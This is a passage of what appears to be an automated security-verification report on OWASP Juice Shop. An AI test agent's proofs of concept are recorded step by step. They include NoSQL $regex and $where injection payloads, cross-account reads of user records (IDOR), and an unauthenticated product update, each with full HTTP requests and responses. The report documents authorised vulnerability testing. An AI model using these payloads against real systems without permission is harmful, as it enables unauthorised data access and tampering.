{"message":"vrf7b5fc6b0 injected message",⟦"id":{"$regex":"(vrf7b5fc6b02bda5a28"}⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: PATCH with balanced $regex operator as id
Verifier's observation: no engine error
⟦"id":{"$regex":"vrf7b5fc6b02bda5a28"}⟧: balanced operator, accepted as filter
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf7b5fc6b0 injected message",⟦"id":{"$regex":"vrf7b5fc6b02bda5a28"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 6** · `GET /rest/products/1/reviews` as account-1 → 200, 369 bytes

```text
Test agent: Read reviews after balanced-operator update
Verifier's observation: no engine error
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 7** · `PATCH /rest/products/reviews` as account-1 → 500, 2669 bytes

```text
Test agent: Repeat malformed $regex operator as id
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf7b5fc6b0 injected message","id":{"$regex":"(vrf7b5fc6b02bda5a28"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Repeat balanced $regex operator as id
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf7b5fc6b0 injected message","id":{"$regex":"vrf7b5fc6b02bda5a28"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 9** · `GET /rest/products/1/reviews` as account-1 → 200, 369 bytes

```text
Test agent: Read reviews after second balanced update
Verifier's observation: no engine error
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 7 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  crafted 500 · 200

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-040-063dfabccb9d2dfe-exchanges.json`, `evidence/T-040-063dfabccb9d2dfe-poc.har`, `evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-http-1.png`, `evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-http-3.png`, `evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-explanation-1.png` · [test details](#details-t-040)

<a id="t-039"></a>
#### 🟦 T-039 · NoSQL $where injection in order tracking — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2027-01-01 21:19 CET | [F-039](../assessment/appsec-assessment-juice-shop-standard.html#t-039) |

Runtime test: no result. Agent stuck: it used the finding's three test plans without a proof. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/track-order/vrf28dcdc5c'%20\|\|%20'1'=='1` | anonymous | 200, 920 bytes |
| 5 | `GET /rest/track-order/vrf28dcdc5c%27%20%7C%7C%20%271%27%3D%3D%272%27` | anonymous | 500, 2560 bytes |
| 9 | `GET /rest/track-order/vrf28dcdc5c%27%20%7C%7C%20%271%27%3D%3D%272` | anonymous | 200, 67 bytes |
| 10 | `GET /rest/track-order/vrf28dcdc5c%27%20%7C%7C%20%271%27%3D%3D%271` | anonymous | 200, 920 bytes |
| 11 | `GET /rest/track-order/vrf28dcdc5c%27%20%26%26%20%271%27%3D%3D%272` | anonymous | 200, 67 bytes |
| 12 | `GET /rest/track-order/vrf28dcdc5c%27%20%7C%7C%20%271%27%3D%3D%272` | anonymous | 200, 67 bytes |
| 13 | `GET /rest/track-order/vrf28dcdc5c%27%20%7C%7C%20%271%27%3D%3D%271` | anonymous | 200, 920 bytes |
| 14 | `GET /rest/track-order/vrf28dcdc5c%27%20%26%26%20%271%27%3D%3D%272` | anonymous | 200, 67 bytes |
| 20 | `GET /rest/track-order/5267-09894f5d29404b2e%27%20%26%26%20%271%27%3D%3D%271` | anonymous | 200, 351 bytes |
| 21 | `GET /rest/track-order/5267-09894f5d29404b2e%27%20%26%26%20%271%27%3D%3D%271%27%20%26%26%2…` | anonymous | 500, 2566 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 10 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — the controls stopped at step 21, where control 'true #1' got HTTP 500: the template does not form a valid statement there.
- **Runtime test** — no result. Agent stuck: it used the finding's three test plans without a proof.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   5267-09894f5d29404b2e' && '1'=='1' && {{predicate}} && 'x'=='x
Responses  baseline 200, 67 B · 200, 351 B; crafted 500 · 200, 920 B · 200, 67 B · 500, 2566 B

the agent said: "The id path parameter is spliced unescaped into a server-side $where JS predicate; true/false predicates injected via js_predicate_template after a valid orderId match will split responses into stable classes, proving injection."

experiment check: the controls stopped at step 21, where control 'true #1' got HTTP 500: the template does not form a valid statement there
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-039-f29aea37928d886f-poc.har` · [test details](#details-t-039)

<a id="t-084"></a>
#### 🟦 T-084 · NoSQL operator injection in review like handler

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟡 Medium, unchanged

**Review** Technical QA needs attention

Runtime test: no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

**Limits:** 2 of 2 locations tested. Undecided at `routes/likeProductReviews.ts:35`, `routes/likeProductReviews.ts:25`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-084)

##### 🟦 Location routes/likeProductReviews.ts:35 · variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-943 · injection | needs-attention | 2027-01-01 21:24 CET | [F-084](../assessment/appsec-assessment-juice-shop-standard.html#t-084) |

Runtime test: no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 5 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 6 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 7 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 8 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 15 | `POST /rest/products/reviews` | account-1 | 200, 316 bytes |
| 16 | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |
| 20 | `POST /rest/products/reviews` | account-1 | 200, 476 bytes |
| 21 | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 9 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 21, where control 'true #1' was refused (HTTP 403).
- **Runtime test** — no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 200, 316 B · 200, 476 B; crafted 400 · 404 · 403, 23 B

the agent said: "Using a not-yet-liked review id, an operator object in id ({$in:[validId]}) still matches the review and increments likes like the plain id would, proving the selector accepts operator objects; this avoids the like-once guard confound seen with the previously-liked id."

experiment check: the controls stopped at step 21, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-084-65bc83780a8905c6-poc.har`, `evidence/T-084-65bc83780a8905c6-nosql-operator-injection-in-review-like-handler-http-1.png`

##### 🟦 Location routes/likeProductReviews.ts:25 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2027-01-01 22:32 CET | [F-084](../assessment/appsec-assessment-juice-shop-standard.html#t-084) |

Runtime test: no result. No proof: the test ran, but no syntax break raised a database error.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `GET /rest/products/60/reviews` | account-1 | 200, 30 bytes |
| 8 | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |
| **10** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **11** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **12** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **13** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-084-9babfef655485711-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Control · step 11** (balanced '$regex') · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrff92085d316afab2a⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Control · step 13** (balanced '$regex') · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrff92085d316afab2a⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Attack · step 10** (syntax break '$regex') · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrff92085d316afab2a⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Attack · step 12** (syntax break '$regex') · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrff92085d316afab2a⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 6 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — no syntax break raised a database error.
- **Runtime test** — no result. No proof: the test ran, but no syntax break raised a database error.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  crafted 400 · 404

the agent said: "The id field in POST /rest/products/reviews is used directly as the MongoDB _id filter without sanitization; an operator object like {"$ne":-1} matches an unintended review and the update result differs from a baseline/negative lookup failure."

experiment check: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof  (plain: no syntax break raised a database error)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-084-9babfef655485711-poc.har`, `evidence/T-084-9babfef655485711-nosql-operator-injection-in-review-like-handler-http-1.png`

### Access control

<a id="t-047"></a>
#### 🟥 T-047 · User list readable by any authenticated user — server.ts:393

**Verified** · confidence medium · 🟠 High, unchanged

**What the test showed:** Another account got the owner's identical answer for a record that names the owner's user name.

**Limits:** 1 of 3 variants tested. Result based on variant variant-001. Tested on a record account-1 already had; nothing was created.

[test details](#details-t-047)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2027-01-01 21:39 CET | [F-047](../assessment/appsec-assessment-juice-shop-standard.html#t-047) |

**What the test showed:** Insecure direct object reference, because account-2 reads the record that account-1 already had.

- ✓ **Access shown:** account-2 got the answer of step 4, identical as compared in code (step 6).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-047; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** cited requests only, on a record account-1 already had; nothing was created
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 3 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **4** | `GET /api/Users/2` | account-1 | 200, 320 bytes |
| **5** | `GET /api/Users/2` | anonymous | 401, 972 bytes |
| **6** | `GET /api/Users/2` | account-2 | 200, 320 bytes |
| **7** | `GET /api/Users/3` | account-2 | 200, 300 bytes |

##### Evidence images

![Evidence image evidence/T-047-c09433ce9300b272-user-list-readable-by-any-authenticated-user-http-1.png](evidence/T-047-c09433ce9300b272-user-list-readable-by-any-authenticated-user-http-1.png)

![Evidence image evidence/T-047-c09433ce9300b272-user-list-readable-by-any-authenticated-user-http-2.png](evidence/T-047-c09433ce9300b272-user-list-readable-by-any-authenticated-user-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-047-c09433ce9300b272-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, which is not an exact quote from its recorded answer.

```text
Test agent's account: A logged-in customer (account-1) used GET /api/Users/:id to read another customer's (account-2's) full user record, including email and role, which an unauthenticated request cannot obtain and which should be restricted to the record's owner or an admin.
```

**Normal request · step 4** · `GET /api/Users/2` as account-1 → 200, 320 bytes

```text
Test agent: account-1 reads its own user record via GET /api/Users/2
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"username":"vrfc82667c4#{1542+4843}","email":"jim@juice-sh.op","role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2027-01-01T19:09:20.568Z","updatedAt":"2027-01-01T20:09:13.482Z","deletedAt":null}}
```

**Control · step 5** · `GET /api/Users/2` as anonymous → 401, 972 bytes

```text
Test agent: Same GET /api/Users/2 without any credentials is rejected
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8
```

**Control · step 6** · `GET /api/Users/2` as account-2 → 200, 320 bytes

```text
Test agent: account-2 reading the same record (GET /api/Users/2) gets the identical record account-1 saw
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"username":"vrfc82667c4#{1542+4843}","email":"jim@juice-sh.op","role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2027-01-01T19:09:20.568Z","updatedAt":"2027-01-01T20:09:13.482Z","deletedAt":null}}
```

**Outcome · step 7** · `GET /api/Users/3` as account-2 → 200, 300 bytes

```text
Test agent: account-2 reads its own record (GET /api/Users/3), confirming accounts get distinct answers for their own id and full c…
```

```http
GET /api/Users/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":3,"username":"","email":"bender@juice-sh.op","role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2027-01-01T19:09:20.568Z","updatedAt":"2027-01-01T19:09:20.568Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — Another account got the owner's identical answer for a record that names the owner's user name.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users/:id

the agent said: "A customer token (account-1) can read another user's record via GET /api/Users/:id, which should be restricted to the owner or admin."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-047-c09433ce9300b272-exchanges.json`, `evidence/T-047-c09433ce9300b272-poc.har`, `evidence/T-047-c09433ce9300b272-user-list-readable-by-any-authenticated-user-http-1.png`, `evidence/T-047-c09433ce9300b272-user-list-readable-by-any-authenticated-user-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-639 · access control | [F-047](../assessment/appsec-assessment-juice-shop-standard.html#t-047) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `server.ts|CWE-639`

##### ▫ Variant variant-003

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-639 · access control | [F-047](../assessment/appsec-assessment-juice-shop-standard.html#t-047) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `server.ts|CWE-639`

<a id="t-055"></a>
#### 🟥 T-055 · Any authenticated user can read any user record by ID — server.ts:395

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2027-01-01 21:41 CET | [F-055](../assessment/appsec-assessment-juice-shop-standard.html#t-055) |

**What the test showed:** Insecure direct object reference, because account-2 reads the record that account-1 already had.

- ✓ **Access shown:** account-2 got the answer of step 7, identical as compared in code (step 11).
- ✓ **Control:** without login: 401 (step 8), so the resource is not open to everyone.
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-055; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a record account-1 already had; nothing was created.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /api/Users` | account-1 | 200, 6934 bytes |
| 3 | `GET /api/Users` | account-2 | 200, 6934 bytes |
| 4 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 5 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| 6 | `GET /api/Users/3` | account-1 | 200, 300 bytes |
| **7** | `GET /api/Users/2` | account-1 | 200, 320 bytes |
| **8** | `GET /api/Users/2` | anonymous | 401, 972 bytes |
| **9** | `GET /api/Users/3` | account-2 | 200, 300 bytes |
| **11** | `GET /api/Users/2` | account-2 | 200, 320 bytes |

##### Evidence images

![Evidence image evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-http-1.png](evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-http-1.png)

![Evidence image evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-http-2.png](evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-http-2.png)

![Evidence image evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-explanation-1.png](evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-055-cb87c1ae8705e82e-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 7, which is not an exact quote from its recorded answer; the excerpt of step 8, which is not an exact quote from its recorded answer; the excerpt of step 9, which is not an exact quote from its recorded answer; the excerpt of step 11, which is not an exact quote from its recorded answer; mark 2, which is not in the answer shown of step 11.

```text
Test agent's account: An authenticated user (account-2) can read another user's (account-1's) full record, including email, via GET /api/Users/2, even though that endpoint requires authentication. No ownership check restricts access to the record's owner.
```

**Normal request · step 7** · `GET /api/Users/2` as account-1 → 200, 320 bytes

```text
Test agent: Owner (account-1) reads its own record
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 8** · `GET /api/Users/2` as anonymous → 401, 972 bytes

```text
Test agent: Same request with no credentials is rejected
⟦401 Unauthorized⟧: Endpoint requires auth; not fully public
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 ⟦401 Unauthorized⟧
content-type: text/html; charset=utf-8
```

**Normal request · step 9** · `GET /api/Users/3` as account-2 → 200, 300 bytes

```text
Test agent: Account-2 reads its own, different record
```

```http
GET /api/Users/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 11** · `GET /api/Users/2` as account-2 → 200, 320 bytes

```text
Test agent: Account-2 requests account-1's record by ID and receives it in full
⟦GET /api/Users/2⟧: Account-2 targets account-1's user ID, not its own
```

```http
⟦GET /api/Users/2⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 9 HTTP responses.
- **Result** — Another account got the owner's identical answer for a record that names the owner's user name.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users/:id

the agent said: "A customer token can read another user's record via GET /api/Users/:id with no ownership check."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /api/Users lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-055-cb87c1ae8705e82e-exchanges.json`, `evidence/T-055-cb87c1ae8705e82e-poc.har`, `evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-htt…`, `evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-htt…`, `evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-exp…` · [test details](#details-t-055)

<a id="t-065"></a>
#### 🟥 T-065 · Product update endpoint lacks authorization

**Verified** · confidence medium · 🟠 High, unchanged

**What the test showed:** A request without a login changed a record that account-1 created; account-1's next read showed its marker.

**Limits:** 2 of 2 locations tested. Confirmed at `server.ts:538`, `server.ts:400`. Tested on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target.

[test details](#details-t-065)

##### 🟥 Location server.ts:538 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2027-01-01 22:01 CET | [F-065](../assessment/appsec-assessment-juice-shop-standard.html#t-065) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-1 created.

- ✓ **Access shown:** without login got the answer (step 5).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-065; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** cited requests only, on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /api/Products` | account-1 | 201, 267 bytes |
| **4** | `GET /api/Products/57` | account-1 | 200, 267 bytes |
| **5** | `PUT /api/Products/57` | anonymous | 200, 267 bytes |
| **6** | `GET /api/Products/57` | account-1 | 200, 267 bytes |

##### Evidence images

![Evidence image evidence/T-065-1c9231ea053314c1-product-update-endpoint-lacks-authorization-http-1.png](evidence/T-065-1c9231ea053314c1-product-update-endpoint-lacks-authorization-http-1.png)

![Evidence image evidence/T-065-1c9231ea053314c1-product-update-endpoint-lacks-authorization-http-2.png](evidence/T-065-1c9231ea053314c1-product-update-endpoint-lacks-authorization-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-065-1c9231ea053314c1-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An attacker with no credentials sent PUT /api/Products/57 and changed the product's description; the owner's read afterward shows the attacker's value persisted, confirming the endpoint performs no authorization check.
```

**Normal request · step 3** · `POST /api/Products` as account-1 → 201, 267 bytes

```text
Test agent: Owner (account-1) creates a test product
```

```http
POST /api/Products HTTP/1.1

{"name":"TestProduct vrf2e4f6189","description":"vrf2e4f6189fe5f94b0","price":10}

HTTP/1.1 201 Created
location: /api/Products/57
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"TestProduct vrf2e4f6189","description":"vrf2e4f6189fe5f94b0","price":10,"updatedAt":"2027-01-01T21:00:54.126Z","createdAt":"2027-01-01T21:00:54.126Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 4** · `GET /api/Products/57` as account-1 → 200, 267 bytes

```text
Test agent: Owner reads back the product, confirming the marked description
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"TestProduct vrf2e4f6189","description":"vrf2e4f6189fe5f94b0","price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:00:54.126Z","updatedAt":"2027-01-01T21:00:54.126Z","deletedAt":null}}
```

**Attack · step 5** · `PUT /api/Products/57` as anonymous → 200, 267 bytes

```text
Test agent: Unauthenticated PUT changes the product's description
⟦PUT /api/Products/57 HTTP/1.1⟧: request sent without any credentials
```

```http
⟦PUT /api/Products/57 HTTP/1.1⟧

{"description":"vrf2e4f618920c31485"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"TestProduct vrf2e4f6189","description":"vrf2e4f618920c31485","price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:00:54.126Z","updatedAt":"2027-01-01T21:01:06.051Z","deletedAt":null}}
```

**Outcome · step 6** · `GET /api/Products/57` as account-1 → 200, 267 bytes

```text
Test agent: Owner's follow-up read shows the attacker's change persisted
⟦"description":"vrf2e4f618920c31485"⟧: attacker's value persisted for the owner
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"TestProduct vrf2e4f6189",⟦"description":"vrf2e4f618920c31485"⟧,"price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:00:54.126Z","updatedAt":"2027-01-01T21:01:06.051Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — A request without a login changed a record that account-1 created; account-1's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "PUT /api/Products/:id lacks an authorization check, so an unauthenticated request can modify a product that account-1 created."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-065-1c9231ea053314c1-exchanges.json`, `evidence/T-065-1c9231ea053314c1-poc.har`, `evidence/T-065-1c9231ea053314c1-product-update-endpoint-lacks-authorization-http-1.png`, `evidence/T-065-1c9231ea053314c1-product-update-endpoint-lacks-authorization-http-2.png`

##### ▫ Location server.ts:538 · variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-862 · access control | [F-065](../assessment/appsec-assessment-juice-shop-standard.html#t-065) |

**Why not confirmed:** Not tested: this location was already confirmed through variant-001.

Cross-run key `server.ts|CWE-862`

##### 🟥 Location server.ts:400 · variant-003

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2027-01-01 22:55 CET | [F-065](../assessment/appsec-assessment-juice-shop-standard.html#t-065) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-2 created.

- ✓ **Access shown:** without login got the answer (step 4).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-065; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** cited requests only, on a resource account-2 created and a request without a login wrote to; the record with the markers stays on the target
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
